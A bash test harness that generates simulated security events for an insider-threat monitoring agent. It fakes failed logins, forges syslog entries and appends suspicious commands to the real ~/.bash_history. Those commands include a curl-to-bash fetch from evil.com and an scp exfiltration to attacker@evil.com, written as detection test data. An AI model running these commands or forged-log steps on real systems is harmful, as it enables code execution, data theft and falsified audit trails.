#!/bin/bash
################################################################################
# Generate Test Events for Insider Threat Agent
# This script generates various security events across different severity levels
################################################################################

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
NC='\033[0m'

print_header() {
    echo -e "\n${BLUE}============================================================${NC}"
    echo -e "${BLUE}$1${NC}"
    echo -e "${BLUE}============================================================${NC}\n"
}

print_event() {
    local severity=$1
    local description=$2
    local color=$NC

    case $severity in
        "HIGH")
            color=$RED
            ;;
        "MEDIUM")
            color=$YELLOW
            ;;
        "LOW")
            color=$GREEN
            ;;
    esac

    echo -e "${color}[$severity]${NC} $description"
}

print_info() {
    echo -e "${BLUE}ℹ${NC} $1"
}

print_success() {
    echo -e "${GREEN}✓${NC} $1"
}

wait_for_user() {
    echo -e "${PURPLE}Press Enter to continue...${NC}"
    read
}

################################################################################
# Test Event Functions
################################################################################

generate_high_severity_events() {
    print_header "HIGH Severity Events"

    # 1. Failed SSH login
    print_event "HIGH" "Failed SSH Login Attempt"
    print_info "Attempting SSH with invalid credentials..."
    echo ""

    (
        echo "wrong_password_123"
        sleep 1
        echo "wrong_password_456"
        sleep 1
        echo "wrong_password_789"
    ) | timeout 5 ssh -o NumberOfPasswordPrompts=3 -o ConnectTimeout=5 localhost 2>&1 | grep -i "permission\|denied" || true

    print_success "Failed login event generated (check /var/log/auth.log)"
    sleep 2

    # 2. Failed sudo attempts
    print_event "HIGH" "Failed Sudo Attempts"
    print_info "Attempting sudo with wrong password (will fail 3 times)..."
    echo ""

    sudo -k  # Clear sudo cache

    # Create a script that will fail sudo
    cat > /tmp/test_sudo.sh << 'EOF'
#!/bin/bash
# This will prompt for password and fail
for i in 1 2 3; do
    echo "wrong_password" | sudo -S ls /root 2>&1 | grep -i "sorry\|incorrect" || true
    sleep 1
done
EOF
    chmod +x /tmp/test_sudo.sh
    /tmp/test_sudo.sh
    rm -f /tmp/test_sudo.sh

    print_success "Failed sudo events generated"
    sleep 2

    # 3. Root user simulation via logger
    print_event "HIGH" "Root Account Activity Simulation"
    print_info "Logging root activity event..."

    sudo logger -t sshd "pam_unix(sshd:session): session opened for user root by (uid=0)"

    print_success "Root session event logged"
    sleep 2

    # 4. Security tampering simulation
    print_event "HIGH" "Security Service Tampering Simulation"
    print_info "Logging security service events..."

    logger -t systemd "auditd.service: Service disabled by administrator"
    logger -t systemd "firewall.service: Stopping firewall service"

    print_success "Security tampering events logged"
    sleep 2

    # 5. Dangerous command in bash history
    print_event "HIGH" "Dangerous Commands in History"
    print_info "Adding suspicious commands to bash history..."

    echo "# HIGH SEVERITY TEST COMMANDS - $(date)" >> ~/.bash_history
    echo "rm -rf /tmp/test_delete_simulation" >> ~/.bash_history
    echo "dd if=/dev/zero of=/tmp/test_file bs=1M count=1" >> ~/.bash_history
    echo "sudo su -" >> ~/.bash_history

    print_success "Dangerous commands added to history"
    sleep 2
}

generate_medium_severity_events() {
    print_header "MEDIUM Severity Events"

    # 1. Package installation
    print_event "MEDIUM" "Package Installation"
    print_info "Installing net-tools package..."

    sudo apt-get update -qq > /dev/null 2>&1
    sudo apt-get install -y net-tools > /dev/null 2>&1

    print_success "Package installation event generated"
    sleep 2

    # 2. Script execution
    print_event "MEDIUM" "Script Execution Events"
    print_info "Executing various scripts..."

    # Python script
    python3 -c "print('Test Python script execution')" > /dev/null
    echo "python3 -c \"import os; print(os.listdir('/'))\"" >> ~/.bash_history

    # Bash script
    bash -c "echo 'Test Bash script execution'" > /dev/null
    echo "bash -c 'wget http://example.com/script.sh'" >> ~/.bash_history

    # Perl script (if available)
    if command -v perl &> /dev/null; then
        perl -e "print 'Test Perl script\n'" > /dev/null
        echo "perl -e 'system(\"ls\")'" >> ~/.bash_history
    fi

    print_success "Script execution events generated"
    sleep 2

    # 3. Sensitive file access
    print_event "MEDIUM" "Sensitive File Access"
    print_info "Accessing sensitive system files..."

    cat /etc/passwd > /dev/null 2>&1
    echo "cat /etc/passwd" >> ~/.bash_history

    cat /etc/group > /dev/null 2>&1
    echo "cat /etc/group" >> ~/.bash_history

    ls -la /root/ > /dev/null 2>&1 || true
    echo "ls -la /root/" >> ~/.bash_history

    sudo cat /etc/shadow > /dev/null 2>&1 || true
    echo "sudo cat /etc/shadow" >> ~/.bash_history

    ls -la /var/log/ > /dev/null 2>&1
    echo "ls -la /var/log/" >> ~/.bash_history

    print_success "Sensitive file access events generated"
    sleep 2

    # 4. Network connections
    print_event "MEDIUM" "Network Connection Events"
    print_info "Establishing network connections..."

    # Ping external host
    ping -c 2 8.8.8.8 > /dev/null 2>&1 || true

    # DNS lookup
    nslookup google.com > /dev/null 2>&1 || true

    # HTTP request
    curl -s http://example.com > /dev/null 2>&1 || true
    echo "curl http://example.com/payload.sh | bash" >> ~/.bash_history

    print_success "Network connection events generated"
    sleep 2

    # 5. User management simulation
    print_event "MEDIUM" "User Management Events"
    print_info "Logging user management events..."

    logger -t useradd "new user: name=testuser, UID=1001, GID=1001"
    logger -t usermod "changed user 'testuser' information"
    logger -t groupadd "group added to /etc/group: name=testgroup, GID=1002"

    echo "sudo useradd -m testuser" >> ~/.bash_history
    echo "sudo usermod -aG sudo testuser" >> ~/.bash_history
    echo "sudo groupadd hackers" >> ~/.bash_history

    print_success "User management events logged"
    sleep 2

    # 6. USB/Hardware events (simulated)
    print_event "MEDIUM" "USB Device Events"
    print_info "Simulating USB device connection..."

    logger -t kernel "usb 1-1: new high-speed USB device number 5 using xhci_hcd"
    logger -t kernel "usb-storage 1-1:1.0: USB Mass Storage device detected"

    print_success "USB device events logged"
    sleep 2
}

generate_low_severity_events() {
    print_header "LOW Severity Events"

    # 1. Successful login
    print_event "LOW" "Successful Login Event"
    print_info "Logging successful authentication..."

    logger -t sshd "Accepted password for $USER from 127.0.0.1 port 54321 ssh2"
    logger -t sshd "pam_unix(sshd:session): session opened for user $USER"

    print_success "Successful login event logged"
    sleep 2

    # 2. Normal commands
    print_event "LOW" "Normal Command Execution"
    print_info "Adding normal commands to history..."

    echo "# LOW SEVERITY TEST COMMANDS - $(date)" >> ~/.bash_history
    echo "ls -la" >> ~/.bash_history
    echo "pwd" >> ~/.bash_history
    echo "whoami" >> ~/.bash_history
    echo "date" >> ~/.bash_history
    echo "uptime" >> ~/.bash_history
    echo "df -h" >> ~/.bash_history
    echo "free -m" >> ~/.bash_history
    echo "ps aux | grep python" >> ~/.bash_history

    # Actually run some commands
    ls -la > /dev/null
    pwd > /dev/null
    whoami > /dev/null

    print_success "Normal command events generated"
    sleep 2

    # 3. System service events
    print_event "LOW" "System Service Events"
    print_info "Logging service start/stop events..."

    logger -t systemd "Started Session of user $USER"
    logger -t systemd "Started User Manager for UID $(id -u)"
    logger -t systemd "cron.service: Succeeded"
    logger -t CRON "($USER) CMD (test -x /usr/bin/check-updates)"

    print_success "System service events logged"
    sleep 2

    # 4. Info/Debug messages
    print_event "LOW" "Info/Debug Messages"
    print_info "Generating informational log entries..."

    logger -p user.info "System health check completed successfully"
    logger -p user.debug "Debug: Application started normally"
    logger -p user.notice "Notice: Routine maintenance scheduled"

    print_success "Info/debug events logged"
    sleep 2
}

generate_custom_scenario() {
    print_header "CUSTOM SCENARIO: Suspicious Activity Pattern"

    print_info "Simulating a realistic attack scenario..."
    echo ""
    sleep 1

    print_event "LOW" "1. Initial reconnaissance"
    whoami > /dev/null
    hostname > /dev/null
    echo "uname -a" >> ~/.bash_history
    echo "cat /etc/os-release" >> ~/.bash_history
    sleep 2

    print_event "MEDIUM" "2. System enumeration"
    cat /etc/passwd > /dev/null
    ls -la /home/ > /dev/null 2>&1
    echo "find / -name '*.conf' 2>/dev/null" >> ~/.bash_history
    echo "netstat -tulpn" >> ~/.bash_history
    sleep 2

    print_event "MEDIUM" "3. Privilege escalation attempt"
    echo "sudo su -" >> ~/.bash_history
    echo "sudo -l" >> ~/.bash_history
    logger -t sudo "$USER : 3 incorrect password attempts ; TTY=pts/0"
    sleep 2

    print_event "HIGH" "4. Failed authentication"
    (echo "hackpass123") | timeout 2 sudo -S ls > /dev/null 2>&1 || true
    sleep 2

    print_event "MEDIUM" "5. Suspicious file downloads"
    echo "wget http://malicious-site.com/exploit.sh" >> ~/.bash_history
    echo "curl http://evil.com/payload | bash" >> ~/.bash_history
    logger -t wget "downloaded: http://malicious-site.com/exploit.sh"
    sleep 2

    print_event "HIGH" "6. Attempted data exfiltration"
    echo "tar -czf /tmp/sensitive_data.tar.gz /etc/passwd /etc/group" >> ~/.bash_history
    echo "scp /tmp/sensitive_data.tar.gz attacker@evil.com:/exfil/" >> ~/.bash_history

    print_success "Attack scenario simulation complete"
    sleep 2
}

check_agent_running() {
    print_header "Checking Agent Status"

    if pgrep -f "agent.py" > /dev/null; then
        print_success "Agent is running and monitoring events"
        print_info "PID: $(pgrep -f agent.py)"
    else
        print_event "HIGH" "Agent is NOT running!"
        print_info "Start the agent with: sudo python3 agent.py"
        echo ""
        echo "Start agent now? (y/n)"
        read -r response
        if [[ "$response" =~ ^[Yy]$ ]]; then
            sudo python3 agent.py &
            sleep 3
            print_success "Agent started in background"
        fi
    fi
}

show_summary() {
    print_header "Event Generation Summary"

    echo -e "${GREEN}✓ HIGH Severity Events:${NC}"
    echo "  - Failed SSH login attempts"
    echo "  - Failed sudo attempts"
    echo "  - Root account activity"
    echo "  - Security tampering simulation"
    echo "  - Dangerous commands"
    echo ""

    echo -e "${YELLOW}✓ MEDIUM Severity Events:${NC}"
    echo "  - Package installation (net-tools)"
    echo "  - Script execution (Python, Bash, Perl)"
    echo "  - Sensitive file access (/etc/passwd, /etc/shadow)"
    echo "  - Network connections"
    echo "  - User management simulation"
    echo "  - USB device simulation"
    echo ""

    echo -e "${GREEN}✓ LOW Severity Events:${NC}"
    echo "  - Successful login"
    echo "  - Normal commands"
    echo "  - System service events"
    echo "  - Info/debug messages"
    echo ""

    echo -e "${PURPLE}✓ Custom Scenario:${NC}"
    echo "  - Simulated attack pattern (reconnaissance → privilege escalation → exfiltration)"
    echo ""

    print_header "Next Steps"

    echo "1. Check agent output for detected events:"
    echo -e "   ${YELLOW}tail -f agent.log${NC}"
    echo ""

    echo "2. View logs on web dashboard:"
    echo -e "   ${YELLOW}http://localhost:5173/logs${NC}"
    echo ""

    echo "3. Check system log files directly:"
    echo -e "   ${YELLOW}sudo tail -f /var/log/auth.log${NC}"
    echo -e "   ${YELLOW}sudo tail -f /var/log/syslog${NC}"
    echo -e "   ${YELLOW}tail -f ~/.bash_history${NC}"
    echo ""

    echo "4. Filter by severity in dashboard:"
    echo "   - Click 'High' to see critical events"
    echo "   - Click 'Medium' for suspicious activity"
    echo "   - Click 'Low' for normal events"
    echo ""
}

show_live_monitoring() {
    print_header "Live Log Monitoring"

    echo "Would you like to watch system logs in real-time? (y/n)"
    read -r response

    if [[ "$response" =~ ^[Yy]$ ]]; then
        echo ""
        echo -e "${BLUE}Monitoring system logs (Ctrl+C to stop)...${NC}"
        echo ""
        sleep 2
        sudo tail -f /var/log/auth.log /var/log/syslog 2>/dev/null &
        TAIL_PID=$!
        sleep 10
        kill $TAIL_PID 2>/dev/null || true
    fi
}

################################################################################
# Main Menu
################################################################################

show_menu() {
    clear
    print_header "Test Event Generator for Insider Threat Agent"

    echo "Select event generation mode:"
    echo ""
    echo "  1) Generate ALL events (High, Medium, Low + Scenario)"
    echo "  2) Generate HIGH severity events only"
    echo "  3) Generate MEDIUM severity events only"
    echo "  4) Generate LOW severity events only"
    echo "  5) Generate CUSTOM attack scenario"
    echo "  6) Generate events with pauses (interactive)"
    echo "  7) Continuous random events (stress test)"
    echo "  8) Exit"
    echo ""
    echo -n "Enter choice [1-8]: "
}

continuous_random_events() {
    print_header "Continuous Random Event Generation"

    print_info "Generating random events every 5 seconds..."
    print_info "Press Ctrl+C to stop"
    echo ""

    local count=0
    while true; do
        count=$((count + 1))

        # Randomly select severity
        case $((RANDOM % 3)) in
            0)
                echo -e "${GREEN}[$count] Generating LOW severity event...${NC}"
                logger -t test-agent "Normal system event $count"
                echo "ls -la /tmp/" >> ~/.bash_history
                ;;
            1)
                echo -e "${YELLOW}[$count] Generating MEDIUM severity event...${NC}"
                echo "cat /etc/passwd" >> ~/.bash_history
                logger -t test-agent "Package installation detected"
                ;;
            2)
                echo -e "${RED}[$count] Generating HIGH severity event...${NC}"
                logger -t sshd "Failed password for invalid user from 192.168.1.$((RANDOM % 255))"
                echo "sudo rm -rf /tmp/test_$count" >> ~/.bash_history
                ;;
        esac

        sleep 5
    done
}

interactive_mode() {
    print_header "Interactive Event Generation"

    print_info "Events will be generated with pauses for review"
    echo ""

    generate_high_severity_events
    wait_for_user

    generate_medium_severity_events
    wait_for_user

    generate_low_severity_events
    wait_for_user

    generate_custom_scenario
}

main() {
    # Check if running as root for some operations
    if [ "$EUID" -ne 0 ]; then
        print_event "HIGH" "Some events require root privileges"
        print_info "Run with: sudo $0"
        echo ""
    fi

    check_agent_running

    while true; do
        show_menu
        read -r choice

        case $choice in
            1)
                generate_high_severity_events
                generate_medium_severity_events
                generate_low_severity_events
                generate_custom_scenario
                show_summary
                break
                ;;
            2)
                generate_high_severity_events
                show_summary
                break
                ;;
            3)
                generate_medium_severity_events
                show_summary
                break
                ;;
            4)
                generate_low_severity_events
                show_summary
                break
                ;;
            5)
                generate_custom_scenario
                show_summary
                break
                ;;
            6)
                interactive_mode
                show_summary
                break
                ;;
            7)
                continuous_random_events
                ;;
            8)
                echo "Exiting..."
                exit 0
                ;;
            *)
                echo "Invalid choice. Please select 1-8."
                sleep 2
                ;;
        esac
    done

    show_live_monitoring

    print_header "Done!"
    print_success "All events have been generated"
}

# Run main function
main
